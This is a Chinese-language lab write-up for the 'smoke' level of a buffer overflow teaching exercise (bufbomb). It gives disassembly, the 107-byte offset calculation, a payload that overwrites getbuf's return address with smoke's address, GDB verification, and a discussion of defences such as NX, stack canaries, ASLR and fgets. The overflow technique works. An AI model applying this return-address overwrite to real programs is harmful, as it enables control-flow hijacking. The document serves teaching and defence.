# 2.1 smoke（必做）：程序没有崩溃能证明内存安全吗？

[实验五 2.1](../实验五.pdf)指定 Level 0 smoke，对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)中的同名关卡。题目要求 `getbuf` 的 `return` 执行后运行 `smoke` 的代码，而不是回到 `test`。下面的地址和输出来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录执行。

## 1. 先找 `getbuf` 的返回地址

看 `test` 在调用 `getbuf` 前后的指令：

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

```asm
 804957f: call   8049c3e <getbuf>
 8049584: mov    %eax,-0xc(%ebp)
```

`call` 把下一条指令的地址 `0x8049584` 留在栈上；`getbuf` 的 `ret` 正常就回到这里。只要这个槽被换成另一个地址，返回后就会去执行那个地址处的代码。

接着看 `getbuf` 怎样使用栈：

```sh
objdump -M att --no-show-raw-insn --disassemble=getbuf materials/bufbomb
```

```asm
08049c3e <getbuf>:
 8049c3e: push   %ebp
 8049c3f: mov    %esp,%ebp
 8049c41: sub    $0x68,%esp
 ...
 8049c47: lea    -0x67(%ebp),%eax
 8049c4a: push   %eax
 8049c4b: call   8049709 <Gets>
 ...
 8049c58: leave
 8049c59: ret
```

传给 `Gets` 的地址是 `$ebp-0x67`，所以缓冲区从那里开始，一直到 `$ebp-1`，共 `0x67`（103）字节。紧接着 `$ebp` 是保存的旧帧指针，`$ebp+4` 是返回地址。从缓冲区开头到返回地址要跨过 `0x67 + 4 = 0x6b`，也就是 107 字节。

`getbuf` 结束时的 `leave` 先把 `%esp` 设为 `%ebp`，再弹出保存在 `$ebp` 的四个字节；随后 `ret` 从 `$ebp+4` 取出返回地址。前 107 字节会被当成普通填充，后面四个字节才会被 `ret` 读走。

## 2. 把 `smoke` 的地址写进返回地址槽

先查 `smoke` 的入口和它实际做了什么：

```sh
objdump -M att --no-show-raw-insn --disassemble=smoke materials/bufbomb
```

```asm
080493d5 <smoke>:
 80493d5: push   %ebp
 80493d6: mov    %esp,%ebp
 ...
 80493de: push   $0x804b047
 80493e3: call   8049120 <puts@plt>
 ...
 80493f0: call   8049dbb <validate>
 ...
 80493fd: call   8049130 <exit@plt>
```

`x/s 0x804b047` 显示 `"Smoke!: You called smoke()"`。`smoke` 不读取栈上的参数，调用 `validate(0)` 后用 `exit(0)` 结束进程。它的入口是 `0x080493d5`；IA-32 按小端序存这个 32 位地址，内存中先出现最低字节，得到 `d5 93 04 08`。

[make_payload.py](make_payload.py) 的前 107 字节是 `A`，最后四个字节是 `smoke` 的地址：

```python
payload = b"A" * OFFSET_TO_RETURN + little_endian(SMOKE)
```

`OFFSET_TO_RETURN` 为 107，`SMOKE` 为 `0x080493D5`。生成的 `build/t01-smoke.hex` 是这 111 个字节的十六进制文本。

## 3. 把输入交给 `bufbomb`，看它是否进入 `smoke`

在 `labs/lab05` 生成原始字节并运行：

```sh
make -B build/t01-smoke.hex
materials/hex2raw < build/t01-smoke.hex > /tmp/lab05-smoke.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-smoke.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Smoke!: You called smoke()
VALID
NICE JOB!
exit=0
```

出现 `Smoke!`、`VALID` 和 `NICE JOB!`，说明程序进入了要求的函数。进程正常结束，退出状态也是 0，但控制流已经不再按 `test` 的调用返回路径执行。把最后四个字节换成无效地址 `0xdeadbeef`、仍保留 107 字节填充，同一程序会打印 `Ouch!: You caused a segmentation fault!`。所以“没有崩溃”只说明这一次进入了能继续执行的位置，不能证明没有越界写入。

## 4. 在 GDB 里看返回地址从 `0x8049584` 变成 `0x80493d5`

在 `Gets` 调用前后和 `smoke` 入口各设一个断点：

```gdb
set pagination off
break *0x8049c4b
break *0x8049c50
break *0x80493d5
run -u 20241003223 < /tmp/lab05-smoke.raw
x/wx $ebp+4
continue
x/wx $ebp+4
p/x ($ebp+4)-($ebp-0x67)
continue
p/x $eip
continue
```

这次运行的关键输出：

```text
Breakpoint 1, 0x08049c4b in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049584
Breakpoint 2, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x080493d5
$1 = 0x6b
Breakpoint 3, 0x080493d5 in smoke ()
$2 = 0x80493d5
```

`0x8049c4b` 停在 `call Gets` 之前，`$ebp+4` 仍是 `test` 中的下一条指令 `0x08049584`。`0x8049c50` 停在 `Gets` 返回之后，同一个槽已经变成 `0x080493d5`；`p/x` 同时确认两者相距 `0x6b` 字节。第三次停在 `smoke` 的第一条指令，说明 `leave` 和 `ret` 已把控制权交给它。这里的 `0x556833c4` 是本次运行的栈地址，会随环境变化；107 字节的帧内偏移和 `smoke` 的入口地址来自这份构建。

## 5. 看 `Gets` 在哪里停，为什么能一路写过去

把 `Gets` 的读循环调出来：

```sh
objdump -M att --no-show-raw-insn --disassemble=Gets materials/bufbomb
```

```asm
08049709 <Gets>:
 804970f: mov    0x8(%ebp),%eax
 8049712: mov    %eax,-0xc(%ebp)
 ...
 8049747: call   8049220 <getc@plt>
 ...
 8049752: cmpl   $0xffffffff,-0x10(%ebp)
 8049756: je     804975e <Gets+0x55>
 8049758: cmpl   $0xa,-0x10(%ebp)
 804975c: jne    8049721 <Gets+0x18>
 ...
 8049721: mov    -0xc(%ebp),%eax
 ...
 804972d: mov    %dl,(%eax)
 ...
 8049767: movb   $0x0,(%eax)
```

每读一个字节，`-0xc(%ebp)` 中的写指针加一，再把字符写到它指向的位置；只有 `getc` 返回 EOF 或字节等于 `0xa`（换行）时才停止，并在末尾补零。传给它的目标地址是 `$ebp-0x67`，这里没有传容量，也没有在 `$ebp+4` 前停下的判断。继续写 107 字节以后，自然就写到保存的 `%ebp` 和返回地址上了。

## 6. 哪些保护能挡住它，这份程序里又有哪些？

先看这份程序的相关标记：

```sh
readelf -W -l materials/bufbomb | grep GNU_STACK
```

输出中 `GNU_STACK` 的权限为 `RW`，没有 `E`。这表示这次没有执行注入到栈上的新机器码，只是把 `ret` 的目标换成程序已有的 `smoke`，所以这个 NX 设置拦不住当前路线。`getbuf` 的反汇编中也没有栈金丝雀的检查。`bufbomb` 的代码地址在这次构建里固定，`0x080493d5` 才能直接写进输入。

要防的是无边界复制。把 `Gets` 换成 `fgets(buf, sizeof buf, stdin)` 并检查长度，越界写入这一步就不会发生。编译器加入栈金丝雀，会在函数返回前发现保存的 `%ebp` 和返回地址被改过；PIE 与 ASLR 让代码和栈的基址变化，写死的地址会失效，但同一帧内的相对偏移仍然可以算出来，存在地址泄漏时也可能被绕过。这些机制分别处理不同环节，不能只用“程序没有崩溃”作结论。

[源码](make_payload.py) · [配套说明](../details/t01-smoke.md) · [实验目录](../README.md)
